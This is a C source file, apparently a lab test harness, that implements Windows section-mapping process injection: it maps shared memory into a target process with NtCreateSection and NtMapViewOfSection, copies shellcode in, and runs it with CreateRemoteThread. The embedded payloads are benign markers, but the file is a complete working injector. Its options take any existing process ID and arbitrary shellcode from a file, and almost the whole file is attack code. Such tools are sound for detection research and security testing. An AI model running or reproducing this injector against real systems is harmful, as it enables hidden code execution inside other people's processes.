/*
 * Technique 2: Section mapping injection
 *
 *   OpenProcess -> NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE)
 *     -> local NtMapViewOfSection (RW)
 *     -> remote NtMapViewOfSection (RX)
 *     -> memcpy into local view -> CreateRemoteThread at remote view
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for the remote thread (default 5000)
 *   --rwx                 map the remote view PAGE_EXECUTE_READWRITE (default: RX)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: sleep for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000

#ifndef SEC_COMMIT
#define SEC_COMMIT 0x08000000
#endif

#ifndef ViewUnmap
#define ViewUnmap 2
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef NTSTATUS (NTAPI *pNtCreateSection)(
    PHANDLE SectionHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PLARGE_INTEGER MaximumSize,
    ULONG SectionPageProtection,
    ULONG AllocationAttributes,
    HANDLE FileHandle);

typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
    HANDLE SectionHandle,
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    SIZE_T CommitSize,
    PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize,
    ULONG InheritDisposition,
    ULONG AllocationType,
    ULONG Win32Protect);

typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(
    HANDLE ProcessHandle,
    PVOID BaseAddress);

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS] [--rwx] [--keep-victim]\n"
        "\n"
        "Technique 2: section mapping injection (NtCreateSection + NtMapViewOfSection).\n"
        "\n"
        "Required target precondition (real target):\n"
        "  --pid PID must name a running same-user process that can be opened with\n"
        "  PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION (plus query/synchronize).\n"
        "  No special thread state, GUI window, loaded module, or Windows-build\n"
        "  offset is required; the injector maps the executable view itself.\n"
        "\n"
        "Lab victim:\n"
        "  Without --pid, app.exe spawns itself as a plain sleeping victim\n"
        "  (--victim --victim-wait MS). This is only a test harness; it creates no\n"
        "  technique-specific precondition and a real target must provide the\n"
        "  access rights above. --victim is an internal mode.\n"
        "\n"
        "Real-target selection and validation:\n"
        "  Use --pid PID to select an existing process. The injector validates the\n"
        "  precondition with OpenProcess and fails cleanly with the OS error if the\n"
        "  process is missing or access is denied. It does not assume arbitrary\n"
        "  real processes satisfy the precondition.\n"
        "\n"
        "Cleanup:\n"
        "  After the remote thread finishes, the remote RX/RWX view and local RW\n"
        "  view are unmapped with NtUnmapViewOfSection and all handles are closed.\n"
        "  No target code/bytes, thread contexts, or permissions are modified.\n",
        g_prog, (int)strlen(g_prog), "");
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static void drain_output(HANDLE h, char *buf, size_t cap, size_t *len)
{
    for (;;) {
        DWORD avail = 0;
        DWORD rd = 0;
        DWORD want;
        if (!h || !PeekNamedPipe(h, NULL, 0, NULL, &avail, NULL) || avail == 0) {
            break;
        }
        want = (DWORD)(cap - 1 - *len);
        if (want == 0) {
            break;
        }
        if (want > avail) {
            want = avail;
        }
        if (!ReadFile(h, buf + *len, want, &rd, NULL) || rd == 0) {
            break;
        }
        *len += rd;
    }
    if (buf && cap > 0) {
        buf[*len < cap ? *len : cap - 1] = '\0';
    }
}

static BOOL wait_for_output(HANDLE h, const char *needle, DWORD timeout_ms,
                            char *buf, size_t cap, size_t *len)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    for (;;) {
        drain_output(h, buf, cap, len);
        if (strstr(buf, needle) != NULL) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

static BOOL spawn_victim(DWORD wait_ms, PROCESS_INFORMATION *pi, HANDLE *stdout_read_out)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 128];
    STARTUPINFOW si;
    SECURITY_ATTRIBUTES sa;
    HANDLE h_in  = NULL;
    HANDLE h_out_r = NULL;
    HANDLE h_out_w = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu",
             exe, (unsigned long)wait_ms);

    ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    if (!CreatePipe(&h_out_r, &h_out_w, &sa, 0)) {
        fprintf(stderr, "[-] CreatePipe(victim stdout) failed (error %lu)\n", GetLastError());
        return FALSE;
    }
    SetHandleInformation(h_out_r, HANDLE_FLAG_INHERIT, 0);

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out_w != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out_w;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)    CloseHandle(h_in);
    if (h_out_w) CloseHandle(h_out_w);
    if (h_err)   CloseHandle(h_err);
    if (ok) {
        if (stdout_read_out) {
            *stdout_read_out = h_out_r;
        } else {
            CloseHandle(h_out_r);
        }
    } else {
        CloseHandle(h_out_r);
    }

    return ok;
}

static int run_victim(DWORD wait_ms)
{
    DWORD start = GetTickCount();
    for (;;) {
        DWORD elapsed = GetTickCount() - start;
        if (elapsed >= wait_ms) {
            break;
        }
        Sleep(wait_ms - elapsed);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

int main(int argc, char **argv)
{
    DWORD target_pid   = 0;
    DWORD victim_wait  = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms   = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int use_rwx = 0;
    int keep_victim = 0;
    int victim_mode = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    HANDLE h_section = NULL;
    HANDLE h_thread = NULL;
    HANDLE h_victim_out = NULL;
    PVOID local_view = NULL;
    PVOID remote_view = NULL;
    SIZE_T local_size = 0;
    SIZE_T remote_size = 0;
    NTSTATUS status;
    DWORD tid = 0;
    DWORD wait_res;
    DWORD thread_code = 0;
    DWORD process_code = 0;
    int process_exited = 0;
    int thread_may_run = 0;
    int rc = 1;
    int i;

    pNtCreateSection pCreateSection = NULL;
    pNtMapViewOfSection pMapView = NULL;
    pNtUnmapViewOfSection pUnmapView = NULL;
    HMODULE h_ntdll;

    ZeroMemory(&pi, sizeof(pi));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--rwx") == 0) {
            use_rwx = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        return run_victim(victim_wait);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 2: section mapping injection\n");
    printf("[*] target precondition: running same-user PID with PROCESS_CREATE_THREAD | "
           "PROCESS_VM_OPERATION (validated by OpenProcess; no thread/window/module state required)\n");
    printf("[*] cleanup: unmap local/remote views with NtUnmapViewOfSection and close handles\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Resolve native section APIs from ntdll. */
    h_ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!h_ntdll) {
        fprintf(stderr, "[-] GetModuleHandleW(ntdll.dll) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    pCreateSection = (pNtCreateSection)(void *)GetProcAddress(h_ntdll, "NtCreateSection");
    pMapView       = (pNtMapViewOfSection)(void *)GetProcAddress(h_ntdll, "NtMapViewOfSection");
    pUnmapView     = (pNtUnmapViewOfSection)(void *)GetProcAddress(h_ntdll, "NtUnmapViewOfSection");
    if (!pCreateSection || !pMapView || !pUnmapView) {
        fprintf(stderr, "[-] failed to resolve ntdll section APIs\n");
        goto cleanup;
    }

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        printf("[*] lab victim: plain sleeping --victim harness (no technique-specific precondition)\n");
        if (!spawn_victim(victim_wait, &pi, &h_victim_out)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu\n", (unsigned long)target_pid);
        Sleep(100); /* let the victim finish loader initialization */
    } else {
        printf("[*] real target selected via --pid %lu; validating access rights\n",
               (unsigned long)target_pid);
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR stale[MAX_PATH + 64];
        DWORD n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(stale, sizeof(stale) / sizeof(stale[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (DeleteFileW(stale)) {
            printf("[*] removed pre-existing temp marker %ls\n", stale);
        }
    }

    /* 1. OpenProcess (also validates the target precondition). */
    h_proc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
                         PROCESS_QUERY_INFORMATION | PROCESS_VM_READ |
                         SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu): target precondition not met "
                "(process missing or lacks PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION access)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (target precondition access rights granted)\n");

    /* 2. NtCreateSection: kernel-backed pagefile section, RWX backing. */
    {
        LARGE_INTEGER max_size;
        max_size.QuadPart = (LONGLONG)sc_size;
        status = pCreateSection(&h_section,
                                SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE |
                                SECTION_QUERY,
                                NULL,
                                &max_size,
                                PAGE_EXECUTE_READWRITE,
                                SEC_COMMIT,
                                NULL);
    }
    if (!NT_SUCCESS(status)) {
        fprintf(stderr, "[-] NtCreateSection failed (status 0x%08lx)\n",
                (unsigned long)status);
        goto cleanup;
    }
    printf("[+] NtCreateSection: handle=0x%p (%lu bytes, SEC_COMMIT/PAGE_EXECUTE_READWRITE)\n",
           h_section, (unsigned long)sc_size);

    /* 3. Map a writable view into the injector. */
    local_view = NULL;
    local_size = sc_size;
    status = pMapView(h_section, GetCurrentProcess(), &local_view, 0, 0, NULL,
                      &local_size, ViewUnmap, 0, PAGE_READWRITE);
    if (!NT_SUCCESS(status) || !local_view) {
        fprintf(stderr, "[-] local NtMapViewOfSection failed (status 0x%08lx)\n",
                (unsigned long)status);
        local_view = NULL;
        goto cleanup;
    }
    printf("[+] local NtMapViewOfSection: 0x%p (%lu bytes, RW)\n",
           local_view, (unsigned long)local_size);

    /* 4. Map an executable view into the target process. */
    remote_view = NULL;
    remote_size = sc_size;
    status = pMapView(h_section, h_proc, &remote_view, 0, 0, NULL,
                      &remote_size, ViewUnmap, 0,
                      use_rwx ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ);
    if (!NT_SUCCESS(status) || !remote_view) {
        fprintf(stderr, "[-] remote NtMapViewOfSection failed (status 0x%08lx)\n",
                (unsigned long)status);
        remote_view = NULL;
        goto cleanup;
    }
    printf("[+] remote NtMapViewOfSection: 0x%p (%lu bytes, %s)\n",
           remote_view, (unsigned long)remote_size,
           use_rwx ? "RWX" : "RX");

    /* 5. Copy shellcode into the local view; it mirrors into the target view. */
    memcpy(local_view, sc, sc_size);
    printf("[+] memcpy into local view: %lu bytes (mirrored into target view)\n",
           (unsigned long)sc_size);

    /* 6. CreateRemoteThread at the remote view. */
    h_thread = CreateRemoteThread(h_proc, NULL, 0,
                                  (LPTHREAD_START_ROUTINE)remote_view,
                                  NULL, 0, &tid);
    if (!h_thread) {
        fprintf(stderr, "[-] CreateRemoteThread failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] CreateRemoteThread: tid=%lu start=0x%p\n",
           (unsigned long)tid, remote_view);
    thread_may_run = 1;

    /* 7. Wait for the injected thread. */
    wait_res = WaitForSingleObject(h_thread, timeout_ms);
    if (wait_res == WAIT_TIMEOUT) {
        fprintf(stderr, "[-] remote thread did not finish within %lu ms "
                        "(leaving remote view mapped to avoid unmapping running code)\n",
                (unsigned long)timeout_ms);
        goto cleanup;
    }
    if (wait_res != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                (unsigned long)wait_res, GetLastError());
        goto cleanup;
    }
    thread_may_run = 0;

    if (GetExitCodeThread(h_thread, &thread_code)) {
        printf("[+] remote thread finished, exit code=0x%lx (%lu)\n",
               (unsigned long)thread_code, (unsigned long)thread_code);
    }

    /* Give the target a moment to finish exiting (exit_error payload). */
    if (WaitForSingleObject(h_proc, 200) == WAIT_OBJECT_0) {
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
    } else {
        printf("[+] target process still running\n");
    }

    /* Verify embedded payload side effects where observable. */
    if (process_exited && !(result_check && strcmp(result_check, "exit_error") == 0)) {
        fprintf(stderr, "[-] target exited unexpectedly during %s (exit code=%lu)\n",
                result_check ? result_check : "custom shellcode",
                (unsigned long)process_code);
        goto cleanup;
    }
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR path[MAX_PATH + 64];
        DWORD n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(path, sizeof(path) / sizeof(path[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            wprintf(L"[+] verified temp file created: %ls\n", path);
        } else {
            fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }
    } else if (result_check && strcmp(result_check, "print_message") == 0) {
        char outbuf[4096];
        size_t outlen = 0;
        if (!spawned) {
            fprintf(stderr, "[-] print_message output is not observable on an existing --pid "
                            "target; use create_temp_file to verify\n");
            goto cleanup;
        }
        if (wait_for_output(h_victim_out, "MutaGen-ICE", timeout_ms,
                            outbuf, sizeof(outbuf), &outlen)) {
            fwrite(outbuf, 1, outlen, stdout);
            fflush(stdout);
            printf("[+] verified print_message output: MutaGen-ICE\n");
        } else {
            fwrite(outbuf, 1, outlen, stdout);
            fflush(stdout);
            fprintf(stderr, "[-] print_message output 'MutaGen-ICE' not observed on victim "
                            "stdout within %lu ms\n", (unsigned long)timeout_ms);
            goto cleanup;
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        if (!process_exited || process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %s%lu\n",
                    process_exited ? "" : "still running (",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    }

    rc = 0;

cleanup:
    /* Unmap the remote view only when no remote thread can still run in it. */
    if (h_proc && remote_view && !process_exited) {
        if (thread_may_run) {
            printf("[*] leaving remote view 0x%p mapped (remote thread did not finish)\n",
                   remote_view);
        } else {
            status = pUnmapView(h_proc, remote_view);
            if (NT_SUCCESS(status)) {
                printf("[+] remote NtUnmapViewOfSection: 0x%p\n", remote_view);
            } else {
                fprintf(stderr, "[-] remote NtUnmapViewOfSection failed (status 0x%08lx)\n",
                        (unsigned long)status);
            }
        }
    }
    if (local_view && pUnmapView) {
        status = pUnmapView(GetCurrentProcess(), local_view);
        if (NT_SUCCESS(status)) {
            printf("[+] local NtUnmapViewOfSection: 0x%p\n", local_view);
        }
    }
    printf("[+] cleanup: closing thread/section/process handles\n");
    if (h_thread)  CloseHandle(h_thread);
    if (h_section) CloseHandle(h_section);
    if (h_proc)    CloseHandle(h_proc);
    if (h_victim_out) CloseHandle(h_victim_out);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
